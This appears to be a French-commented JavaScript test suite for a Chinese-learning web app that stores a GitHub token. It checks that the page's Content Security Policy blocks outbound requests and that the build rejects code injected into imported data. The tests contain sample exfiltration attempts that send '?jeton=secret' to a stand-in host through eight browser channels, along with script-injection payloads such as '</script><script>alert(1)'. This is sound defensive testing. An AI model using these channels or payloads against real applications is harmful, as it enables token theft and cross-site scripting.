// L'app garde un jeton GitHub sur le téléphone et publie des données relevées par
// un import automatique dans des documents de tiers. Deux protections, testées ici
// (17/12/2026) : la page ne peut demander quelque chose qu'à son site et à la
// sauvegarde GitHub, et le build refuse tout code venu de l'import.
const test = require("node:test");
const assert = require("node:assert");
const fs = require("fs"), path = require("path");
const { spawnSync } = require("child_process");
const { kit, APP } = require("./outils");

const AILLEURS = "https://ailleurs.example";
const CORS = { "access-control-allow-origin": "*", "access-control-allow-headers": "*",
  "access-control-allow-methods": "GET,POST,PATCH" };

/* Ouvre l'app avec un faux Internet : toute demande hors du site est notée dans
   `sorties` et reçoit une réponse. `sansPolitique` sert de témoin. */
async function ouvrir(moteur, { sansPolitique = false } = {}) {
  const app = await kit.ouvrirApp(APP, { moteur });
  const sorties = [];
  await app.page.addInitScript(() => {
    window.__csp = [];
    document.addEventListener("securitypolicyviolation", e => window.__csp.push(e.effectiveDirective + " " + e.blockedURI));
  });
  await app.page.route(u => u.hostname !== "127.0.0.1" && u.protocol.startsWith("http"), route => {
    const req = route.request(), u = req.url();
    sorties.push(u);
    if (req.method() === "OPTIONS") return route.fulfill({ status: 204, headers: CORS });
    const brut = u.startsWith("https://gist.githubusercontent.com/");
    const corps = brut ? '{"cards":[],"app":"lianxi"}' : JSON.stringify({ id: "g1", files: {
      "lianxi-progression.json": { truncated: true, raw_url: "https://gist.githubusercontent.com/moi/g1/raw/f.json" } } });
    return route.fulfill({ status: 200, headers: CORS, contentType: "application/json", body: corps });
  });
  if (sansPolitique) {
    const html = fs.readFileSync(path.join(APP, "index.html"), "utf8");
    const nu = html.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, "");
    /* Une page sans politique du tout ferait passer ce témoin pour de mauvaises raisons : le
       premier test, lui, échoue alors. */
    await app.page.route(app.url, route => route.fulfill({ status: 200, contentType: "text/html; charset=utf-8", body: nu }));
  }
  await app.page.reload();
  await app.page.waitForLoadState("load");
  return { ...app, sorties };
}

/* Les voies par lesquelles une page envoie quelque chose sans la quitter. */
async function essayerDEnvoyer(page) {
  await page.evaluate(async dehors => {
    const u = voie => `${dehors}/${voie}?jeton=secret`;
    await fetch(u("fetch"), { method: "POST", body: "secret", mode: "no-cors" }).catch(() => {});
    try { const x = new XMLHttpRequest(); x.open("GET", u("xhr")); x.send(); } catch (e) {}
    try { navigator.sendBeacon(u("beacon"), "secret"); } catch (e) {}
    new Image().src = u("image");
    for (const [tag, attr, voie] of [["script", "src", "script"], ["iframe", "src", "cadre"], ["link", "href", "style"]]) {
      const el = document.createElement(tag);
      if (tag === "link") el.rel = "stylesheet";
      el[attr] = u(voie);
      document.body.appendChild(el);
    }
    const f = document.createElement("form");
    f.method = "post"; f.action = u("formulaire"); f.target = "cadre-temoin";
    const cible = document.createElement("iframe"); cible.name = "cadre-temoin";
    document.body.append(cible, f); f.submit();
  }, AILLEURS);
  await page.waitForTimeout(800);
}

for (const moteur of ["webkit", "chromium"]) {
  test(`${moteur} : une demande vers un autre site échoue`, async () => {
    const app = await ouvrir(moteur);
    try {
      await essayerDEnvoyer(app.page);
      assert.deepStrictEqual(app.sorties, [], "des demandes sont sorties de l'app");
      const refus = await app.page.evaluate(() => window.__csp);
      assert.ok(refus.some(r => r.startsWith("connect-src")), "le refus ne vient pas de la politique : " + refus);
    } finally { await app.fermer(); }
  });

  test(`${moteur} : témoin, sans la politique la même demande part`, async () => {
    const app = await ouvrir(moteur, { sansPolitique: true });
    try {
      await essayerDEnvoyer(app.page);
      for (const voie of ["fetch", "xhr", "image", "script", "formulaire"])
        assert.ok(app.sorties.some(s => s.includes("/" + voie)), `voie ${voie} non observée : le test ne prouverait rien`);
    } finally { await app.fermer(); }
  });

  test(`${moteur} : sauvegarde GitHub, tracé, voix rejouée et icônes ne sont pas bloqués`, async () => {
    const app = await ouvrir(moteur);
    try {
      const r = await app.page.evaluate(async () => {
        localStorage.setItem("lianxi-sync", JSON.stringify({ token: "jeton-de-test" }));
        await pousserGist();              // création
        await pousserGist();              // mise à jour
        const relu = await tirerGist();   // contenu tronqué : second appel sur gist.githubusercontent.com
        await chargerTrace();
        const zone = document.createElement("div");
        document.body.appendChild(zone);
        HW.create(zone, "好", { width: 200, height: 200, charDataLoader: (ch, ok) => ok({ strokes: STROKES[ch].s, medians: STROKES[ch].m }) });
        /* Un son d'un dixième de seconde, comme la prise de voix relue depuis un blob. */
        const n = 800, o = new DataView(new ArrayBuffer(44 + n * 2));
        const txt = (p, s) => [...s].forEach((c, i) => o.setUint8(p + i, c.charCodeAt(0)));
        txt(0, "RIFF"); o.setUint32(4, 36 + n * 2, true); txt(8, "WAVEfmt "); o.setUint32(16, 16, true);
        o.setUint16(20, 1, true); o.setUint16(22, 1, true); o.setUint32(24, 8000, true); o.setUint32(28, 16000, true);
        o.setUint16(32, 2, true); o.setUint16(34, 16, true); txt(36, "data"); o.setUint32(40, n * 2, true);
        const son = new Audio(URL.createObjectURL(new Blob([o.buffer], { type: "audio/wav" })));
        const lu = await new Promise(fin => {
          son.onloadeddata = () => fin(true); son.onerror = () => fin(false); son.load(); setTimeout(() => fin("délai"), 4000);
        });
        const icones = await Promise.all(["icon.svg", "apple-touch-icon.png"].map(src => new Promise(fin => {
          const i = new Image(); i.onload = () => fin(true); i.onerror = () => fin(false); i.src = src;
        })));
        return { carte: Array.isArray(relu.cards), trace: !!zone.querySelector("svg"), lu, icones, refus: window.__csp };
      });
      assert.deepStrictEqual(r.refus, []);
      assert.ok(r.carte && r.trace, JSON.stringify(r));
      assert.notStrictEqual(r.lu, false, "le son enregistré ne se relit pas");
      assert.deepStrictEqual(r.icones, [true, true]);
      assert.ok(app.sorties.some(s => s.startsWith("https://api.github.com/gists")));
      assert.ok(app.sorties.some(s => s.startsWith("https://gist.githubusercontent.com/")));
    } finally { await app.fermer(); }
  });
}

/* Le build, côté Python : les deux fichiers que l'import écrit sont des données. */
test("le build refuse du code dans les fichiers de l'import et les balises dans les données", () => {
  const essai = `
import sys, tempfile, pathlib
sys.dont_write_bytecode = True
sys.path.insert(0, sys.argv[1])
import update_vocab as u
def refuse(f):
    try: f(); return False
    except SystemExit: return True
def lire(texte):
    p = pathlib.Path(tempfile.mkdtemp()) / "essai.js"
    p.write_text(texte, encoding="utf-8")
    return lambda: u.lire_donnees(p, ("L",))
bon = '/* note */\\nconst L = {\\n  "a": ["// pas un commentaire", "b",], // fin\\n};\\n'
assert not refuse(lire(bon)), "données valides refusées"
pieges = {
  "code après": bon + 'fetch("https://ailleurs.example");',
  "code avant": 'fetch(1);' + bon,
  "code dans l'objet": 'const L = {"a": alert(1)};',
  "autre nom": bon + 'const M = {};',
  "pas de saut de ligne final": bon + "// x",
  "séparateur de ligne": bon + '// x\\u2028alert(1)',
  "retour chariot": bon + '// x\\ralert(1)',
  "fin de script": 'const L = {"a": "</script><script>alert(1)</script>"};',
  "faux commentaire": "const L = {}; '/*'; alert(1); '*/'",
  "chaîne continuée": 'const L = {"a": ["x/*\\\\\\r\\n"]}; alert(1); {let q=["*/"]};',
}
passes = [n for n, t in pieges.items() if not refuse(lire(t))]
assert not passes, "acceptés : %s" % passes
assert refuse(lambda: u.assembler([("EMBED_VOCAB", [{"hanzi": "</script>"}])])), "balise dans les données acceptée"
u.check_phrases_supports(u.PHRASES_SUPPORTS)
u.lire_lecons(u.LECONS_MANUEL)
`;
  const r = spawnSync("python3", ["-c", essai, path.join(APP, "..", "tools")], { encoding: "utf8" });
  assert.strictEqual(r.status, 0, r.stderr);
});
